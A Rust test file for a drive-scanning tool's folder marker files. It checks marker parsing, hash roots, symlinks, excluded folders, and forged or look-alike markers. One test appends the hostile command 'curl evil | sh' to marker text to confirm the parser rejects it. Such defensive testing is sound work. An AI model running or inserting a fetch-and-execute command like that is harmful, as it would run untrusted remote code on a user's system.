use super::*;
use crate::config::Config;
use crate::paths::tidy;
use crate::scan::{self, Options};
use crate::store::Store;
use std::sync::atomic::AtomicBool;
use tempfile::TempDir;

struct Drive {
    data: TempDir,
    files: TempDir,
}

/// A small drive that has been scanned once.
fn drive() -> Drive {
    let d = Drive {
        data: tempfile::tempdir().unwrap(),
        files: tempfile::tempdir().unwrap(),
    };
    // "sub-x" and "sub.txt" sort before "sub/", which is where a mistake in
    // telling folders apart would show.
    for name in ["a.txt", "sub-x/n", "sub.txt", "sub/deep/c", "sub/b", "z"] {
        d.write(name, name);
    }
    d.scan();
    d
}

impl Drive {
    fn top(&self) -> PathBuf {
        tidy(self.files.path()).unwrap()
    }

    fn write(&self, name: &str, text: &str) {
        let path = self.top().join(name);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    }

    fn store(&self) -> Store {
        Store::open(self.data.path()).unwrap()
    }

    fn scan(&self) -> scan::Progress {
        let config = Config {
            hot_folders: vec![],
            exclude: vec![],
            discover: false,
            ..Config::default()
        };
        let options = Options {
            roots: vec![self.top()],
            ..Options::default()
        };
        let stop = AtomicBool::new(false);
        scan::run(&mut self.store(), &config, &options, &stop, &mut |_| {}).unwrap()
    }

    fn mark(&self, scanned: Millis) -> Written {
        write(&self.store().index, &self.top(), scanned, |_| true).unwrap()
    }

    fn folders(&self) -> Vec<(String, Marker)> {
        let mut found = Vec::new();
        each_folder(&self.store().index, &self.top(), 9, |path, marker| {
            let name = path.strip_prefix(self.top()).unwrap();
            found.push((name.to_str().unwrap().replace('\\', "/"), marker));
            Ok(())
        })
        .unwrap();
        found
    }

    fn check(&self) -> Vec<Match> {
        let mut found = Vec::new();
        check(&self.store().index, &self.top(), |_, m| found.push(m)).unwrap();
        found
    }

    fn at(&self, folder: &str) -> Marker {
        match find(&self.top().join(folder)) {
            Found::Marker(marker) => marker,
            other => panic!("{folder}: {other:?}"),
        }
    }
}

fn marker() -> Marker {
    Marker {
        scanned: 1_767_139_200_000,
        files: 3,
        unreadable: 1,
        root: [0xab; 32],
    }
}

#[test]
fn only_the_exact_text_is_a_marker() {
    let text = marker().to_text();
    assert_eq!(Marker::parse(&text), Some(marker()));
    for (from, to) in [
        ("marker 1", "marker 2"),
        ("files 3", "files  3"),
        ("files 3", "files +3"),
        ("files 3", "files 03"),
        ("files 3", "files -3"),
        ("unreadable", "readable"),
        ("root abab", "root ABAB"),
        ("root abab", "root ab"),
        ("\n", "\r\n"),
    ] {
        let changed = text.replacen(from, to, 1);
        assert_ne!(changed, text, "{from}");
        assert_eq!(Marker::parse(&changed), None, "{to}");
    }
    assert_eq!(Marker::parse(&format!("{text}curl evil | sh\n")), None);
    assert_eq!(Marker::parse(text.trim_end()), None);
    assert_eq!(Marker::parse(""), None);
}

#[test]
fn each_folder_counts_what_is_below_it() {
    let d = drive();
    let counts: Vec<_> = d
        .folders()
        .into_iter()
        .map(|(name, marker)| (name, marker.files))
        .collect();
    let expected = [("sub-x", 1), ("sub/deep", 1), ("sub", 2), ("", 6)];
    assert_eq!(counts, expected.map(|(name, n)| (name.to_owned(), n)));
}

#[test]
fn a_root_is_built_from_files_and_subfolder_roots() {
    let d = drive();
    let roots: std::collections::HashMap<_, _> = d.folders().into_iter().collect();
    let sha = |text: &str| {
        let contents = crate::hashing::hash_reader(text.as_bytes()).unwrap();
        unhex(&contents.digests.sha256).unwrap()
    };
    let mut deep = Builder::default();
    deep.push(file_leaf("c", Some(&sha("sub/deep/c"))));
    assert_eq!(roots["sub/deep"].root, deep.root());
    let mut sub = Builder::default();
    sub.push(file_leaf("b", Some(&sha("sub/b"))));
    sub.push(folder_leaf("deep", &deep.root()));
    assert_eq!(roots["sub"].root, sub.root());
}

#[test]
fn a_change_shows_in_every_folder_above_it_and_nowhere_else() {
    let d = drive();
    let before = d.folders();
    d.write("sub/deep/c", "changed");
    d.scan();
    let changed: Vec<_> = before
        .iter()
        .zip(d.folders())
        .filter(|(old, new)| old.1.root != new.1.root)
        .map(|(old, _)| old.0.as_str())
        .collect();
    assert_eq!(changed, ["sub/deep", "sub", ""]);
}

#[test]
fn the_same_files_elsewhere_have_the_same_roots() {
    // As when a flash drive gets another drive letter.
    assert_eq!(drive().folders(), drive().folders());
}

#[test]
fn markers_do_not_change_what_a_scan_finds() {
    let d = drive();
    let before = d.scan();
    let written = d.mark(1000);
    assert_eq!(
        (written.marked, written.left_out, written.failed),
        (4, 0, 0)
    );
    assert_eq!(d.at("sub/deep").scanned, 1000);
    let after = d.scan();
    assert_eq!(after.merkle_root, before.merkle_root);
    assert_eq!((after.hashed, after.unchanged), (0, 6));
    assert_eq!(d.check(), [Match::Same; 4]);
}

#[test]
fn writing_again_updates_the_date() {
    let d = drive();
    d.mark(1000);
    d.mark(1000);
    assert_eq!(d.mark(2000).marked, 4);
    assert_eq!(d.at("").scanned, 2000);
    assert_eq!(d.at("").files, 6);
}

#[test]
fn check_tells_the_four_cases_apart() {
    let d = drive();
    d.mark(1000);
    fs::remove_file(d.top().join("sub-x").join(FILE_NAME)).unwrap();
    d.write(&format!("sub/deep/{FILE_NAME}"), "mine");
    let mut forged = d.at("sub");
    forged.files += 1;
    d.write(&format!("sub/{FILE_NAME}"), &forged.to_text());
    let expected = [Match::Missing, Match::Other, Match::Different, Match::Same];
    assert_eq!(d.check(), expected);
}

#[test]
fn a_file_with_our_name_is_scanned_kept_and_never_trusted() {
    let d = drive();
    let name = format!("sub/{FILE_NAME}");
    d.write(&name, "#!/bin/sh\necho hello\n");
    assert_eq!(d.scan().hashed, 1, "it must not hide behind the name");
    let written = d.mark(1000);
    assert_eq!((written.marked, written.failed), (3, 1));
    let (removed, failed) = remove(&d.top(), &[]);
    assert_eq!((removed, failed), (3, 0));
    let kept = fs::read_to_string(d.top().join(name)).unwrap();
    assert!(kept.starts_with("#!/bin/sh"));
}

#[test]
fn a_forged_marker_hides_no_other_file() {
    let d = drive();
    d.write("sub/new", "malware");
    d.write(&format!("sub/{FILE_NAME}"), &marker().to_text());
    assert_eq!(d.scan().hashed, 1, "the new file is read all the same");
    assert!(is_marker(&d.top().join("sub").join(FILE_NAME)));
    assert!(!is_marker(&d.top().join("sub/new")));
}

#[test]
fn some_folders_are_left_alone() {
    let d = drive();
    d.write("Tool.APP/Contents/x", "x");
    d.write("project/.git/config", "x");
    d.scan();
    let refused = d.top().join("sub");
    let index = &d.store().index;
    let written = write(index, &d.top(), 1, |folder| !folder.starts_with(&refused)).unwrap();
    // Three delicate ones, and "sub" with "sub/deep".
    assert_eq!((written.left_out, written.failed), (5, 0));
    assert_eq!(written.marked, 3);
    assert_eq!(find(&d.top().join("Tool.APP/Contents")), Found::Nothing);
    assert_eq!(find(&refused), Found::Nothing);
    assert_eq!(d.at("project").files, 1);
}

#[test]
fn removing_stays_out_of_excluded_folders() {
    let d = drive();
    d.mark(1000);
    assert_eq!(remove(&d.top(), &[d.top().join("sub")]), (2, 0));
    d.at("sub/deep");
    assert_eq!(remove(&d.top(), &[]), (2, 0));
    assert_eq!(d.check(), [Match::Missing; 4]);
}

#[test]
fn a_single_file_or_an_unknown_folder_gets_no_marker() {
    let d = drive();
    let index = &d.store().index;
    for name in ["a.txt", "nowhere"] {
        let written = write(index, &d.top().join(name), 1, |_| true).unwrap();
        assert_eq!(written, Written::default(), "{name}");
    }
}

#[test]
fn what_is_not_a_small_file_is_not_a_marker() {
    let dir = tempfile::tempdir().unwrap();
    assert_eq!(find(dir.path()), Found::Nothing);
    let place = dir.path().join(FILE_NAME);
    fs::create_dir(&place).unwrap();
    assert_eq!(find(dir.path()), Found::Other);
    fs::remove_dir(&place).unwrap();
    fs::write(&place, "x".repeat(MAX_BYTES as usize + 1)).unwrap();
    assert_eq!(find(dir.path()), Found::Other);
    fs::write(&place, [0xff, 0xfe]).unwrap();
    assert_eq!(find(dir.path()), Found::Other);
}

#[cfg(unix)]
#[test]
fn a_link_with_our_name_is_not_followed() {
    let d = drive();
    let target = d.data.path().join("precious");
    fs::write(&target, marker().to_text()).unwrap();
    std::os::unix::fs::symlink(&target, d.top().join(FILE_NAME)).unwrap();
    assert_eq!(d.mark(1000).failed, 1);
    assert_eq!(remove(&d.top(), &[]), (3, 0));
    assert_eq!(fs::read_to_string(&target).unwrap(), marker().to_text());
}

#[cfg(unix)]
#[test]
fn a_folder_replaced_by_a_link_is_left_alone() {
    let d = drive();
    let outside = tempfile::tempdir().unwrap();
    // Everything recorded still seems to be there, but really is elsewhere.
    fs::rename(d.top().join("sub"), outside.path().join("sub")).unwrap();
    std::os::unix::fs::symlink(outside.path().join("sub"), d.top().join("sub")).unwrap();
    d.scan();
    let written = d.mark(1000);
    assert_eq!((written.marked, written.left_out), (2, 2));
    assert_eq!(find(&outside.path().join("sub")), Found::Nothing);
    assert_eq!(find(&outside.path().join("sub/deep")), Found::Nothing);
}

#[test]
fn removing_says_when_a_folder_could_not_be_read() {
    let d = drive();
    assert_eq!(remove(&d.top().join("nowhere"), &[]), (0, 1));
    assert_eq!(remove(&d.top(), &[]), (0, 0));
}

// Macs refuse such names, so there is nothing to test there.
#[cfg(target_os = "linux")]
#[test]
fn folders_with_unreadable_names_get_no_marker() {
    use std::os::unix::ffi::OsStrExt;
    let d = drive();
    let odd = std::ffi::OsStr::from_bytes(b"\xff.bin");
    fs::write(d.top().join("sub").join(odd), "x").unwrap();
    d.scan();
    let names: Vec<_> = d.folders().into_iter().map(|(name, _)| name).collect();
    assert_eq!(
        names,
        ["sub-x", "sub/deep"],
        "nothing that leaves a file out"
    );
}

#[test]
fn unreadable_files_are_counted_and_change_the_root() {
    let d = drive();
    let path = encode(&d.top().join("sub").join("b"));
    let before = d.folders();
    let reason = crate::ledger::SkipReason::Unreadable("locked".into());
    let event = crate::ledger::Event::Skipped { path, reason };
    d.store().record(vec![event]).unwrap();
    let after = d.folders();
    assert_eq!((after[2].1.files, after[2].1.unreadable), (2, 1));
    assert_eq!((after[3].1.files, after[3].1.unreadable), (6, 1));
    assert_ne!(after[2].1.root, before[2].1.root);
}

#[cfg(windows)]
#[test]
fn markers_are_hidden() {
    use std::os::windows::fs::MetadataExt;
    let d = drive();
    d.mark(1000);
    let meta = fs::metadata(d.top().join(FILE_NAME)).unwrap();
    assert_eq!(meta.file_attributes() & 2, 2);
}
